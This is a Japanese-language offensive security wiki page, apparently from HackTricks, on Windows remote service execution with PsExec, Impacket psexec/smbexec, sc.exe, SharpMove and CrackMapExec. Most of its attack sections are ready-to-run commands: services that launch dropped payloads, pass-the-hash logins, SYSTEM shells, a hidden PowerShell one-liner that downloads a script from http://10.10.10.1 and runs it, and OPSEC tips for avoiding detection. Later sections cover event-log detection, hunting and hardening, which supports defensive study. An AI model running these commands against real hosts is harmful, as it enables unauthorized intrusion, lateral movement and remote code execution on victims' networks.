# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>リモートサービス実行（PsExec、WinExec、ScExec、SMBExec、SCMExec）

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>どのように動作するか

これらの手法は、SMB/RPC経由でWindows Service Control Manager（SCM）をリモートから悪用し、標的ホスト上でコマンドを実行します。Service Control Manager Remote Protocol（SCMR）は、リモートコンピューター上のWindowsサービスを構成および制御するためのRPCベースのインターフェースです。十分な権限があれば、オペレーターはバイナリパスにコマンドを含むサービスを作成または再構成し、そのサービスを開始してリモートで実行できます。<sup>[[5]](#references)</sup>一般的な流れは次のとおりです：

1. SMB/RPC（TCP/445）経由で標的に認証します。選択した手法でファイルの配置や出力の取得に必要な場合は、ADMIN$共有にアクセスします。
2. 実行ファイルをコピーするか、サービスが実行するLOLBASコマンドラインを指定します。
3. SCM（MS-SCMR over \PIPE\svcctl）経由でリモートサービスを作成し、そのコマンドまたはバイナリを指定します。
4. サービスを開始してペイロードを実行し、必要に応じて名前付きパイプ経由で標準入力／標準出力を取得します。
5. サービスを停止して後処理を行います（サービスと配置したバイナリを削除します）。

Requirements/prereqs:
- 標的上のローカル管理者（SeCreateServicePrivilege）、または標的上でサービスを作成する明示的な権限が必要です。
- SMB（445）に接続でき、ホストのファイアウォールでリモートサービス管理が許可されている必要があります。ファイルの配置や出力の取得にADMIN$を使用する手法では、ADMIN$が利用可能でなければなりません。
- UACのリモート制限：ローカルアカウントでは、組み込みのAdministratorを使用するかLocalAccountTokenFilterPolicy=1を設定しない限り、トークンフィルタリングによってネットワーク経由の管理者アクセスがブロックされることがあります。
- KerberosとNTLM：ホスト名／FQDNを使用するとKerberosが有効になります。IPアドレスで接続すると、多くの場合NTLMにフォールバックします（セキュリティ強化された環境ではブロックされる可能性もあります）。

サービスアカウントが指定されていない場合、`CreateService`は`LocalSystem`を使用し、広範なローカル権限を持ちます。これが、SCM経由の実行が成功した場合の影響が大きい理由です。これによってUACやMicrosoft Defenderが自動的に無効になるわけではありません。呼び出し元には引き続きリモートSCMの権限が必要です。また、エンドポイント制御によってサービスやペイロードが検査またはブロックされることがあります。<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>sc.exeによる手動のScExec／WinExec

以下に、最小限のサービス作成方法を示します。サービスイメージには、配置したEXE、またはcmd.exeやpowershell.exeのようなLOLBASを指定できます。

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- サービスではないEXEを開始するとタイムアウトエラーが発生しますが、実行自体は行われます。
- よりOPSECに配慮するには、ファイルレスコマンド（cmd /c、powershell -enc）を優先するか、配置したアーティファクトを削除してください。

詳細な手順はこちら：https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>ツールと使用例

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals の PsExec.exe

- SMBを使ってADMIN$にPSEXESVC.exeを配置し、一時サービス（既定名はPSEXESVC）をインストールして、名前付きパイプ経由でI/Oを中継する、定番の管理ツールです。
- 使用例:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- WebDAV経由でSysinternals Liveから直接起動できます:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- サービスのインストール／アンインストールイベントが記録され（-rを使用しない限り、サービス名は通常PSEXESVC）、実行中にC:\Windows\PSEXESVC.exeが作成されます。

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py（PsExec風）

- RemCom風のサービスを内蔵しています。一時的なサービスバイナリ（通常はランダムな名前）をADMIN$経由で配置し、サービス（通常の既定名はRemComSvc）を作成して、名前付きパイプ経由でI/Oを中継します。

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Kaliでは、Impacketのサンプルは`/usr/share/doc/python3-impacket/examples/`にある場合があります。パスワードが指定されていない場合、ツールが入力を求めます。Impacketの`-k`はNTLMの代わりにKerberos認証を要求し、通常は現在の資格情報キャッシュまたは指定された資格情報を使用します。

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

痕跡
- C:\Windows\内の一時EXE（ランダムな8文字）。サービス名は、変更しない限りRemComSvcが既定です。

### <span class="translation-source-anchor" id="impacket-smbexecpy-smbexec"></span>Impacket smbexec.py（SMBExec）

- cmd.exeを起動する一時サービスを作成し、I/Oに名前付きパイプを使用します。通常、EXE全体のペイロードの配置を避け、コマンド実行はセミインタラクティブです。

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateralとSharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral)（C#）は、サービスベースの実行など、複数のラテラルムーブメント手法を実装しています。

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove)は、SCMを介した認証済みのリモート実行や、サービスの変更／作成など、他の複数のWindowsメカニズムに対応しています。

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- CrackMapExecを使って、さまざまなバックエンド（psexec/smbexec/wmiexec）経由で実行することもできます:

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SharpMoveによるSCMExec

SCMアクションは、`WindowsDebug`という名前のサービスを作成し、リモートホスト上にすでに存在するペイロードを指定します。<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC、検知、痕跡

PsExec風の手法を使った場合に一般的なホスト／ネットワーク上の痕跡:
- 対象側で、使用した管理者アカウントに対するSecurity 4624（ログオンの種類3）および4672（特別な特権）のイベント。
- Security 5140/5145のファイル共有および詳細なファイル共有イベント。ADMIN$へのアクセスや、サービスバイナリ（例: PSEXESVC.exeまたはランダムな8文字の.exe）の作成／書き込みが記録されます。
- 対象側でのサービスインストールを示す、Service Control Managerによる**System** 7045。サービス名はPSEXESVC、RemComSvc、またはカスタム名（`-r` / `-service-name`）などです。これはサービスがインストールされたことを示すものであり、そのイメージが実行されたことを示すものではありません。利用可能な場合は、タイムスタンプとイメージパスをプロセスイベント、または一致するサービスイメージのプリフェッチエントリと照合します。<sup>[[4]](#references)</sup>
- Sysmon 1（プロセス作成）：services.exe またはサービスイメージ、3（ネットワーク接続）、C:\Windows\内の11（ファイル作成）、17/18（パイプ作成／接続）：\\.\pipe\psexesvc、\\.\pipe\remcom_*などのパイプ、またはランダム化された同等の名前。
- Sysinternals EULA のレジストリアーティファクト：オペレーターのホスト上で HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1（抑制されていない場合）。

ハンティングのアイデア
- ImagePath に cmd.exe /c、powershell.exe、または TEMP の場所が含まれるサービスのインストールを検知します。
- ParentImage が C:\Windows\PSEXESVC.exe であるプロセスや、LOCAL SYSTEM として実行され、シェルを起動する services.exe の子プロセスの作成を調べます。
- 末尾が -stdin/-stdout/-stderr の名前付きパイプや、よく知られた PsExec クローンのパイプ名にフラグを立てます。

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>よくある問題のトラブルシューティング
- サービス作成時に「アクセスが拒否されました (5)」となる場合：実際にはローカル管理者ではない、ローカルアカウントに対する UAC のリモート制限がある、または EDR の改ざん防止機能がサービスのバイナリパスをブロックしている可能性があります。
- `The network path was not found (53)`、または ADMIN$ に接続できない場合：ファイアウォールが SMB/RPC をブロックしているか、管理共有が無効になっています。
- Kerberos は失敗し、NTLM はブロックされる場合：IP ではなくホスト名/FQDN で接続し、適切な SPN を確認するか、Impacket の使用時にチケットとともに -k/-no-pass を指定します。
- サービスの起動がタイムアウトしてもペイロードが実行された場合：実際のサービスバイナリではないため想定される動作です。出力をファイルに記録するか、ライブ I/O には smbexec を使用します。

## <span class="translation-source-anchor" id="hardening-notes"></span>セキュリティ強化に関する注意事項
- Windows 11 24H2 および Windows Server 2025 では、アウトバウンド接続（および Windows 11 のインバウンド接続）で SMB 署名が既定で必須です。有効な認証情報を使った正当な PsExec の利用には影響しませんが、署名のない SMB リレー攻撃を防ぎ、署名に対応していないデバイスに影響する場合があります。<sup>[[2]](#references)</sup>
- 新しい SMB クライアントの NTLM ブロック機能（Windows 11 24H2/Server 2025）により、IP アドレスで接続する場合や Kerberos 非対応サーバーに接続する場合に、NTLM へのフォールバックが妨げられることがあります。セキュリティ強化された環境では、NTLM ベースの PsExec/SMBExec が機能しなくなります。Kerberos（ホスト名/FQDN）を使用するか、正当な必要性がある場合は例外を設定してください。<sup>[[2]](#references)</sup>
- 最小権限の原則：ローカル管理者のメンバーシップを最小限にし、Just-in-Time/Just-Enough Admin を優先し、LAPS を適用して、7045 のサービスインストールを監視・アラートします。

## <span class="translation-source-anchor" id="see-also"></span>関連項目

- WMI ベースのリモート実行（多くの場合、よりファイルレス）：

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM ベースのリモート実行：

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Windows Server 2025 と Windows 11 における SMB セキュリティの強化](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Windows マシンを掌握するための認証情報の使用 - パート 2（PSExec とサービス）](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – システム イベント ログを使用した予期しない再起動のトラブルシューティング](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - Service Control Manager Remote Protocol の概要](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - LocalSystem アカウント](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - `CreateService` 関数](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
